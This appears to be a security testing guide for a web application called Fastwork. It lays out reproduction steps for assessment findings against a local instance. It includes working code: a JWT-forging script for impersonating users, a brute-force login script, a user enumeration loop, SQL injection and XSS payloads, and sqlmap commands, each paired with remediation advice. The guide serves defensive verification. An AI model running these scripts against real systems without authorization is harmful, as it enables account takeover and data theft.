# Fastwork Security Testing Guide

This document provides step-by-step instructions for reproducing the security findings identified in the assessment.

---

## Prerequisites

- Node.js 18+ installed
- npm or yarn package manager
- The application running (default: `http://localhost:3333`)

---

## Critical Vulnerability: JWT Token Forgery

### Step 1: Obtain the JWT Secret

The secret is hardcoded in `apps/api/.env`:
```bash
JWT_SECRET="<REDACTED_JWT_SECRET>"
```

### Step 2: Forge a Session Token

Using Node.js with the `jose` library:

```javascript
// forge-session.js
const { SignJWT } = require('jose');
const secret = new TextEncoder().encode('<REDACTED_JWT_SECRET>');

// Forge token for any user ID
const forgeToken = async (userId) => {
  const token = await new SignJWT({})
    .setProtectedHeader({ alg: 'HS256' })
    .setSubject(userId)
    .setIssuedAt()
    .setExpirationTime('7d')
    .sign(secret);
  
  console.log(`Forged token for user ${userId}: ${token}`);
  return token;
};

forgeToken('user-id-123');
```

### Step 3: Use Forged Token

```bash
# Get any user's profile by forging their session
curl -H "Cookie: fastwork_session=FORGED_TOKEN" \
  http://localhost:3333/api/users/me
```

**Remediation**: Rotate the secret and use environment variables from a secure secrets manager.

---

## High: Brute Force Attack on Login

### Step 1: Create a Target Account

```bash
# Register a test account
curl -X POST http://localhost:3333/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Test User",
    "email": "target@example.com",
    "password": "mysecretpassword123",
    "passwordConfirmation": "mysecretpassword123"
  }'
```

### Step 2: Brute Force Attack Script

```bash
#!/bin/bash
# brute-force.sh
TARGET_EMAIL="target@example.com"
PASSWORDS=("password1" "password2" "password3" "admin123" "qwerty" "123456" "letmein")

for pass in "${PASSWORDS[@]}"; do
  response=$(curl -s -X POST http://localhost:3333/api/auth/login \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"$TARGET_EMAIL\",\"password\":\"$pass\"}")
  
  if echo "$response" | grep -q "session"; then
    echo "[SUCCESS] Password found: $pass"
    break
  else
    echo "[FAILED] Trying: $pass"
  fi
done
```

**Remediation**: Implement rate limiting on login endpoint.

---

## Medium: User Enumeration via Public Profile

### Test Endpoint

```bash
# Check if a user ID exists
curl http://localhost:3333/api/users/12345

# If user exists, you get 200 OK with profile
# If user doesn't exist, you get 404 Not Found
```

### Enumeration Script

```bash
#!/bin/bash
# enumerate-users.sh
for i in $(seq 1 100); do
  response=$(curl -s -o /dev/null -w "%{http_code}" \
    http://localhost:3333/api/users/$i)
  
  if [ "$response" = "200" ]; then
    echo "User ID $i exists"
  fi
done
```

**Remediation**: Add rate limiting and logging for profile access.

---

## Testing: SQL Injection in Project Filters

### Test Category Filter

```bash
# Normal request
curl "http://localhost:3333/api/projects?category=software"

# Test for SQL injection (if not properly sanitized)
curl "http://localhost:3333/api/projects?category=software' OR '1'='1"
curl "http://localhost:3333/api/projects?category=software' UNION SELECT * FROM users--"
```

**Expected**: Zod validation should reject invalid inputs.

---

## Testing: IDOR on Contract Endpoints

### Access Another User's Contract

```bash
# 1. Login as user A
curl -X POST http://localhost:3333/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"userA@example.com","password":"pass"}' \
  -c /tmp/cookies.txt

# 2. Get user A's contracts
curl -b /tmp/cookies.txt http://localhost:3333/api/contracts | jq '.contracts[0].id'

# 3. Try to access contract B's details with user A's token
curl -b /tmp/cookies.txt \
  http://localhost:3333/api/contracts/CONTRACT_B_ID
```

**Expected**: Should return 403 Forbidden if IDOR protection is working.

---

## Testing: Wallet Access

### Check Another User's Wallet

```bash
# Login as user A
curl -X POST http://localhost:3333/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"userA@example.com","password":"pass"}' \
  -c /tmp/cookies.txt

# Try to access wallet (should only show own wallet)
curl -b /tmp/cookies.txt http://localhost:3333/api/wallet/balance
```

**Current Implementation**: Wallet service properly validates `userId` matches authenticated user.

---

## Testing: Error Handling Information Disclosure

### Test 400 Error

```bash
# Invalid JSON
curl -X POST http://localhost:3333/api/auth/register \
  -H "Content-Type: application/json" \
  -d 'not json'

# Missing required fields
curl -X POST http://localhost:3333/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"name":"Test"}'
```

**Expected**: Error response should not contain stack traces.

---

## Testing: XSS in User Content

### Test Bio Field

```bash
# Register with XSS payload in bio (if allowed)
curl -X POST http://localhost:3333/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "name": "XSS Test",
    "email": "xss@test.com",
    "password": "password",
    "passwordConfirmation": "password",
    "bio": "<script>alert(document.domain)</script>"
  }'
```

**Note**: The bio field should be sanitized before rendering.

---

## Automated Testing with sqlmap

```bash
# Test project category parameter
sqlmap -u "http://localhost:3333/api/projects" \
  --data "category=software" \
  --level 3 \
  --risk 2

# Test with cookie authentication
sqlmap -u "http://localhost:3333/api/contracts" \
  --cookie "fastwork_session=YOUR_TOKEN" \
  --level 3
```

---

## Remediation Verification

### After Fixing JWT Secret

```bash
# 1. Rotate the secret
# 2. Update .env with a new 64+ character secret
# 3. Generate new secret: node -e "console.log(require('crypto').randomBytes(32).toString('hex'))"
# 4. Logout all users (invalidate existing tokens)
# 5. Test login with new secret
```

### Verifying Rate Limiting

```bash
# After implementing rate limiting, test with many rapid requests
for i in {1..100}; do
  curl -s -X POST http://localhost:3333/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"email":"test@example.com","password":"wrong"}'
done
```

**Expected**: After ~5-10 requests, should get 429 Too Many Requests.

---

## Security Headers Verification

```bash
# Check current headers
curl -I http://localhost:3333/api/health

# Expected headers
# - X-DNS-Prefetch-Control
# - X-Frame-Options
# - X-Content-Type-Options
# - X-XSS-Protection
# - Strict-Transport-Security
# - Content-Security-Policy
# - Referrer-Policy
```

---

## Summary Checklist

- [ ] Rotate JWT secret
- [ ] Implement rate limiting on auth endpoints
- [ ] Review error handling for sensitive data exposure
- [ ] Add rate limiting to public profile endpoint
- [ ] Verify XSS prevention on all user inputs
- [ ] Add security headers (Permissions-Policy, COOP/COEP)
- [ ] Test all IDOR vulnerabilities
- [ ] Verify SQL injection protection
- [ ] Review wallet service access controls
- [ ] Audit demo credentials usage
